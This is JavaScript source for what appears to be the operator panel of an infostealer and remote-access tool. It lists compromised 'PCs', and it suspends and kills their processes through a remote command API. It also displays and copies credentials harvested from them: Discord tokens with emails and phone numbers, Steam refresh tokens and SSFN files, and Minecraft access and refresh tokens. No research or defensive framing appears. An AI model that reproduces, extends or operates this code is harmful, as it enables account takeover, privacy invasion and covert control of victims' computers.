    var tbody = document.createElement('tbody');
    tbody.id = 'proc-tbody';
    ptable.appendChild(tbody);
    wrap.appendChild(ptable);
    pcm.content.appendChild(wrap);

    ptable.addEventListener('click', function (ev) {
      var btn = ev.target.closest('.act-btn');
      if (!btn || btn.disabled) return;
      var tr = btn.closest('tr');
      if (!tr) return;
      processAction(parseInt(btn.dataset.pid, 10), btn.dataset.name, btn.dataset.action, tr);
    });

    renderProcTable();
  }

  function actionBtn(action, p, title, cls) {
    var b = document.createElement('button');
    b.type = 'button';
    b.className = 'icon-btn act-btn ' + cls;
    b.title = title + ' — ' + (p.name || p.pid);
    b.setAttribute('aria-label', title + ' — ' + (p.name || p.pid));
    b.innerHTML = iconHtml(action === 'pause' ? 'pause' : action === 'resume' ? 'play' : 'stop');
    b.dataset.action = action;
    b.dataset.pid = String(p.pid);
    b.dataset.name = p.name || ('PID ' + p.pid);
    if (p.status === 'stopped') { if (action === 'pause') b.disabled = true; }
    else if (action === 'resume') b.disabled = true;
    return b;
  }

  function renderProcTable() {
    var tbody = document.getElementById('proc-tbody');
    var countEl = document.getElementById('proc-count');
    if (!tbody) return;

    var hr = tbody.parentElement.querySelector('thead tr');
    if (hr) {
      PROC_COLS.forEach(function (col) {
        var th = hr.querySelector('th[data-key="' + col.key + '"]');
        if (!th) return;
        th.textContent = '';
        th.appendChild(document.createTextNode(col.label));
        if (pm.sort.key === col.key) {
          var ind = document.createElement('span');
          ind.className = 'sort-ind';
          ind.textContent = pm.sort.dir === 1 ? ' ▲' : ' ▼';
          th.appendChild(ind);
          th.setAttribute('aria-sort', pm.sort.dir === 1 ? 'ascending' : 'descending');
        } else {
          th.removeAttribute('aria-sort');
        }
      });
    }

    var q = pm.q.trim().toLowerCase();
    var list = pm.procs.filter(function (p) {
      if (!q) return true;
      return String(p.pid).indexOf(q) !== -1 ||
             String(p.name || '').toLowerCase().indexOf(q) !== -1 ||
             String(p.user || '').toLowerCase().indexOf(q) !== -1;
    });
    sortProcs(list);
    if (countEl) {
      countEl.textContent = q
        ? list.length + ' / ' + pm.procs.length + ' shown'
        : pm.procs.length + ' shown · ' + pm.total + ' total';
    }
    tbody.innerHTML = '';
    list.forEach(function (p) {
      var tr = document.createElement('tr');
      var tdPid = document.createElement('td');
      tdPid.className = 'num';
      tdPid.textContent = p.pid;
      var tdName = document.createElement('td');
      tdName.className = 'p-name strong';
      tdName.textContent = p.name || '?';
      tdName.title = p.name || '';
      var tdUser = document.createElement('td');
      tdUser.className = 'muted';
      tdUser.textContent = p.user || '—';
      tdUser.title = p.user || '';
      var tdCpu = document.createElement('td');
      tdCpu.className = 'tnum';
      tdCpu.textContent = fmtPct(p.cpu);
      var tdMem = document.createElement('td');
      tdMem.className = 'tnum';
      tdMem.textContent = fmtMem(p.mem_mb);
      var tdSt = document.createElement('td');
      var stTxt = STATUS_EN[p.status] || p.status;
      if (stTxt) {
        var badge = document.createElement('span');
        badge.className = 'badge-status' + (p.status === 'stopped' ? ' st-stopped' : '');
        badge.textContent = stTxt;
        tdSt.appendChild(badge);
      } else {
        tdSt.className = 'muted';
        tdSt.textContent = '—';
      }
      tr.appendChild(tdPid);
      tr.appendChild(tdName);
      tr.appendChild(tdUser);
      tr.appendChild(tdCpu);
      tr.appendChild(tdMem);
      tr.appendChild(tdSt);
      if (CAN_PROC) {
        var tdAct = document.createElement('td');
        tdAct.className = 'td-actions';
        tdAct.appendChild(actionBtn('pause', p, 'Suspend', 'act-pause'));
        tdAct.appendChild(actionBtn('resume', p, 'Resume', 'act-resume'));
        tdAct.appendChild(actionBtn('stop', p, 'Kill', 'act-stop'));
        tr.appendChild(tdAct);
      }
      tbody.appendChild(tr);
    });
    if (!list.length) {
      var trEmpty = document.createElement('tr');
      var tdEmpty = document.createElement('td');
      tdEmpty.colSpan = CAN_PROC ? 7 : 6;
      tdEmpty.className = 'muted';
      tdEmpty.style.textAlign = 'center';
      tdEmpty.style.padding = '18px';
      tdEmpty.textContent = pm.procs.length ? 'No process matches the filter.' : 'No process returned by this PC.';
      trEmpty.appendChild(tdEmpty);
      tbody.appendChild(trEmpty);
    }
  }

  /* ---------- Discord / Steam / Minecraft: shared account card ---------- */
  function accountCard(kind, title, source, rows) {
    var card = document.createElement('div');
    card.className = 'acc-card';

    var head = document.createElement('div');
    head.className = 'acc-head';
    var left = document.createElement('div');
    left.className = 'acc-head-left';
    left.innerHTML = iconHtml(kind);
    var nm = document.createElement('span');
    nm.className = 'acc-name strong';
    nm.textContent = title || 'Unknown';
    left.appendChild(nm);
    head.appendChild(left);
    if (source) {
      var tag = document.createElement('span');
      tag.className = 'tag tag-' + kind;
      tag.textContent = source;
      head.appendChild(tag);
    }
    card.appendChild(head);

    var grid = document.createElement('div');
    grid.className = 'info-grid info-grid-sm';
    var shown = 0;
    rows.forEach(function (r) {
      var v = String(r[1] == null ? '' : r[1]).trim();
      if (!v) return;
      var unk = isUnknown(v);
      appendInfoRow(grid, r[0], unk ? (v || 'Not available') : v, unk);
      shown++;
    });
    if (!shown) {
      var p = document.createElement('p');
      p.className = 'acc-none muted';
      p.textContent = 'No detailed information available.';
      card.appendChild(p);
    } else {
      card.appendChild(grid);
    }
    return card;
  }

  function renderDiscord(result) {
    result = result || {};
    var wrap = document.createElement('div');
    wrap.className = 'acc-wrap';
    var accounts = Array.isArray(result.accounts) ? result.accounts : [];
    if (!accounts.length) {
      var p = document.createElement('p');
      p.className = 'acc-none muted';
      p.textContent = 'No Discord account found on this PC.';
      wrap.appendChild(p);
    } else {
      accounts.forEach(function (a) {
        var rows = [
          ['Source',       a.source],
          ['Display Name', a.display_name],
          ['Username',     a.username],
          ['ID',           a.id],
          ['Email',        a.email],
          ['Phone',        a.phone],
          ['Type',         a.nitro],
          ['Token',        a.token || a.token_preview]
        ];
        wrap.appendChild(accountCard('discord', a.display_name || a.username || 'Unknown', a.source, rows));
      });
    }
    pcm.content.appendChild(wrap);
  }

  function renderSteam(result) {
    result = result || {};
    var wrap = document.createElement('div');
    wrap.className = 'acc-wrap';
    var accounts = Array.isArray(result.accounts) ? result.accounts : [];
    if (!accounts.length) {
      var p = document.createElement('p');
      p.className = 'acc-none muted';
      p.textContent = 'No Steam account found on this PC.';
      wrap.appendChild(p);
    } else {
      accounts.forEach(function (a) {
        var rows = [
          ['Account Name',  a.account_name],
          ['Persona Name',  a.persona_name],
          ['SteamID64',     a.steam_id],
          ['Refresh Token', a.token ? a.token : 'None']
        ];
        if (a.token && a.token_exp) rows.push(['Token Expires', a.token_exp]);
        if (a.token && a.token_ip)  rows.push(['Token IP',      a.token_ip]);
        wrap.appendChild(accountCard('steam', a.persona_name || a.account_name || 'Unknown', null, rows));
      });
    }

    var ssfn = Array.isArray(result.ssfn_files) ? result.ssfn_files : [];
    if (ssfn.length) {
      var card = document.createElement('div');
      card.className = 'acc-card';
      var head = document.createElement('div');
      head.className = 'acc-head';
      var left = document.createElement('div');
      left.className = 'acc-head-left';
      left.innerHTML = iconHtml('steam');
      var nm = document.createElement('span');
      nm.className = 'acc-name strong';
      nm.textContent = 'SSFN files';
      left.appendChild(nm);
      head.appendChild(left);
      var tag = document.createElement('span');
      tag.className = 'tag tag-steam';
      tag.textContent = ssfn.length + ' file(s)';
      head.appendChild(tag);
      card.appendChild(head);
      var list = document.createElement('div');
      list.className = 'ssfn-list';
      ssfn.forEach(function (f) {
        var chip = document.createElement('span');
        chip.className = 'ssfn-chip';
        chip.textContent = f;
        list.appendChild(chip);
      });
      card.appendChild(list);
      wrap.appendChild(card);
    }
    pcm.content.appendChild(wrap);
  }

  function renderMinecraft(result) {
    result = result || {};
    var wrap = document.createElement('div');
    wrap.className = 'acc-wrap';
    var accounts = Array.isArray(result.accounts) ? result.accounts : [];
    var usernamesOnly = result.usernames_only || {};

    if (!accounts.length && !Object.keys(usernamesOnly).length) {
      var p = document.createElement('p');
      p.className = 'acc-none muted';
      p.textContent = 'No Minecraft account found on this PC.';
      wrap.appendChild(p);
      pcm.content.appendChild(wrap);
      return;
    }

    accounts.forEach(function (a) {
      var rows = [
        ['Source',       a.source],
        ['Username',     a.username],
        ['UUID',         a.uuid],
        ['Access Token', a.access_token]
      ];
      if (a.refresh_token && a.refresh_token !== 'Aucun') {
        rows.push(['Refresh Token', a.refresh_token]);
      }
      wrap.appendChild(accountCard('minecraft', a.username || 'Unknown', a.source, rows));
    });

    Object.keys(usernamesOnly).forEach(function (source) {
      var names = usernamesOnly[source] || [];
      if (!names.length) return;
      var card = document.createElement('div');
      card.className = 'acc-card';
      var head = document.createElement('div');
      head.className = 'acc-head';
      var left = document.createElement('div');
      left.className = 'acc-head-left';
      left.innerHTML = iconHtml('minecraft');
      var nm = document.createElement('span');
      nm.className = 'acc-name strong';
      nm.textContent = 'Accounts without valid token';
      left.appendChild(nm);
      head.appendChild(left);
      var tag = document.createElement('span');
      tag.className = 'tag tag-minecraft';
      tag.textContent = source;
      head.appendChild(tag);
      card.appendChild(head);
      var grid = document.createElement('div');
      grid.className = 'info-grid info-grid-sm';
      names.forEach(function (n, i) {
        appendInfoRow(grid, 'Account ' + (i + 1), n, false);
      });
      card.appendChild(grid);
      wrap.appendChild(card);
    });
    pcm.content.appendChild(wrap);
  }

  /* ---------- processes actions ---------- */
  function setProcNotice(state, msg) {
    var box = document.getElementById('proc-notice');
    if (!box) return;
    box.innerHTML = '';
    if (!msg) return;
    var n = document.createElement('div');
    n.className = 'notice ' + (state === true ? 'notice-ok' : state === false ? 'notice-bad' : 'notice-warn');
    if (state === true) n.innerHTML = iconHtml('check');
    if (state === false) n.innerHTML = iconHtml('alert');
    var s = document.createElement('span');
    s.textContent = msg;
    n.appendChild(s);
    box.appendChild(n);
  }

  async function processAction(pid, name, action, tr) {
    if (!pm.machineId) return;
    if (action === 'stop') {
      var ok = await window.appConfirm({
        title: 'Kill process',
        message: 'Kill "' + name + '" (PID ' + pid + ') on this PC? The process will be force-closed.',
        confirmText: 'Kill'
      });
      if (!ok) return;
    }
    var btns = tr ? tr.querySelectorAll('.act-btn') : [];
    btns.forEach(function (b) { b.disabled = true; });
    setProcNotice(null, 'Action "' + action + '" sent to "' + name + '" (PID ' + pid + ')…');
    try {
      var r = await fetch('/api/machines/' + encodeURIComponent(pm.machineId) + '/command', {
        method: 'POST',
        headers: { 'Content-Type': 'application/json', 'X-CSRF-Token': CSRF, 'Accept': 'application/json' },
        body: JSON.stringify({ command: 'proc_action', params: { pid: pid, name: name, action: action } })
      });
      if (r.status === 401) { window.location.href = '/login'; return; }
      var data = await r.json().catch(function () { return {}; });
      if (!r.ok || !data.ok) throw new Error(data.error || ('HTTP ' + r.status));
      followAction(data.command_id, pid, name, action, tr, 0);
    } catch (e) {
      btns.forEach(function (b) { b.disabled = false; });
      setProcNotice(false, 'Action failed: ' + e.message);
    }
  }

  function followAction(cid, pid, name, action, tr, tries) {
    setTimeout(async function () {
      if (!pm.machineId || (tr && !tr.isConnected)) return;
      try {
        var r = await fetch('/api/machines/' + encodeURIComponent(pm.machineId) + '/commands/' + cid,
          { cache: 'no-store', headers: { 'Accept': 'application/json' } });
        if (r.status === 401) { window.location.href = '/login'; return; }
        if (!r.ok) throw new Error('HTTP ' + r.status);
        var data = await r.json();
        var c = data && data.command;
        if (!data || !data.ok || !c) throw new Error('command not found');
        if (c.status === 'pending') {
          if (tries > 90) throw new Error('no answer from the PC (timeout)');
          followAction(cid, pid, name, action, tr, tries + 1);
          return;
        }
        if (tr) tr.querySelectorAll('.act-btn').forEach(function (b) { b.disabled = false; });
        if (c.status === 'done') {
          var res = c.result || {};
          var nm = res.name || name;
          var pd = res.pid || pid;
          setProcNotice(true, '"' + nm + '" (' + pd + ') ' + (ACTION_DONE[action] || 'handled') + '. Re-collect to refresh the list.');
        } else {
          setProcNotice(false, c.error || 'The action failed on this PC.');
        }
      } catch (e) {
        if (tr) tr.querySelectorAll('.act-btn').forEach(function (b) { b.disabled = false; });
        setProcNotice(false, 'Cannot follow the action: ' + e.message);
      }
    }, 2000);
  }

  /* ---------- copy ---------- */
  function plainAll(cat, result) {
    result = result || {};
    if (cat === 'sysinfo') {
      return SYS_FIELDS.map(function (f) {
        var raw = String(result[f[0]] == null ? '' : result[f[0]]).trim();
        return f[1] + ': ' + (isUnknown(raw) ? 'Not available' : raw);
      }).join('\n');
    }
    if (cat === 'reseau') {
      if (Array.isArray(result.adapters) && result.adapters.length) {
        return result.adapters.map(function (a) {
          var lines = ['[' + (a.name || 'Adapter') + (a.status ? ' — ' + a.status : '') + ']'];
          adapterRows(a).forEach(function (r) { lines.push('  ' + r[0] + ': ' + r[1]); });
          return lines.join('\n');
        }).join('\n');
      }
      var raw = String(result.ips == null ? '' : result.ips).trim();
      return 'IP addresses:\n' + (raw || 'Not available');
    }
    if (cat === 'discord') {
      var accs = Array.isArray(result.accounts) ? result.accounts : [];
      if (!accs.length) return 'Discord: no account found.';
      return accs.map(function (a) {
        return [
          '[' + (a.source || 'Discord') + ']',
          '  Display Name: ' + (a.display_name || '—'),
          '  Username: '     + (a.username || '—'),
          '  ID: '           + (a.id || '—'),
          '  Email: '        + (a.email || '—'),
          '  Phone: '        + (a.phone || '—'),
          '  Type: '         + (a.nitro || '—'),
          '  Token: '        + (a.token || a.token_preview || '—')
        ].join('\n');
      }).join('\n\n');
    }
    if (cat === 'steam') {
      var accs = Array.isArray(result.accounts) ? result.accounts : [];
      var ssfn = Array.isArray(result.ssfn_files) ? result.ssfn_files : [];
      var out = [];
      accs.forEach(function (a) {
        out.push('[' + (a.persona_name || a.account_name || 'Steam') + ']');
        out.push('  Account Name: ' + (a.account_name || '—'));
        out.push('  SteamID64: '    + (a.steam_id || '—'));
        if (a.token) {
          out.push('  Refresh Token: ' + a.token);
          if (a.token_exp) out.push('  Token Expires: ' + a.token_exp);
          if (a.token_ip)  out.push('  Token IP: '      + a.token_ip);
        } else {
          out.push('  Refresh Token: None');
        }
        out.push('');
      });
      if (ssfn.length) out.push('SSFN files: ' + ssfn.join(', '));
      return out.join('\n') || 'Steam: no account found.';
    }
    if (cat === 'minecraft') {
      var accs = Array.isArray(result.accounts) ? result.accounts : [];
      var uOnly = result.usernames_only || {};
      var out = [];
      accs.forEach(function (a) {
        out.push('[' + (a.source || 'Minecraft') + ']');
        out.push('  Username: '     + (a.username || '—'));
        out.push('  UUID: '         + (a.uuid || '—'));
        out.push('  Access Token: ' + (a.access_token || '—'));
        if (a.refresh_token && a.refresh_token !== 'Aucun') {
          out.push('  Refresh Token: ' + a.refresh_token);
        }
        out.push('');
      });
      Object.keys(uOnly).forEach(function (source) {
        var names = uOnly[source] || [];
        if (!names.length) return;
        out.push('[' + source + ' — no token]');
        names.forEach(function (n) { out.push('  ' + n); });
        out.push('');
      });
      return out.join('\n') || 'Minecraft: no account found.';
    }
    var lines = sortProcs(pm.procs.slice()).map(function (p) {
      return String(p.pid) + '  ' + (p.name || '?') + '  ' + fmtMem(p.mem_mb) + (p.user ? '  ' + p.user : '');
    });
    return 'Processes (' + lines.length + ' shown of ' + pm.total + '):\n' + lines.join('\n');
  }

  function copyText(text, btn) {
    var flash = function () {
      if (!btn) return;
      btn.classList.add('copied');
      setTimeout(function () { btn.classList.remove('copied'); }, 1200);
    };
    if (navigator.clipboard && window.isSecureContext) {
      navigator.clipboard.writeText(text).then(flash, function () { fallbackCopy(text); flash(); });
    } else {
      fallbackCopy(text);
      flash();
    }
  }

  function fallbackCopy(text) {
    var ta = document.createElement('textarea');
    ta.value = text;
    ta.setAttribute('readonly', '');
    ta.style.cssText = 'position:fixed;top:-9999px;opacity:0;';
    document.body.appendChild(ta);
    ta.select();
    try { document.execCommand('copy'); } catch (e) { /* browser without clipboard */ }
    ta.remove();
  }

  fetchMachines();
  setInterval(fetchMachines, REFRESH_MS);
  setInterval(tick, 1000);
})();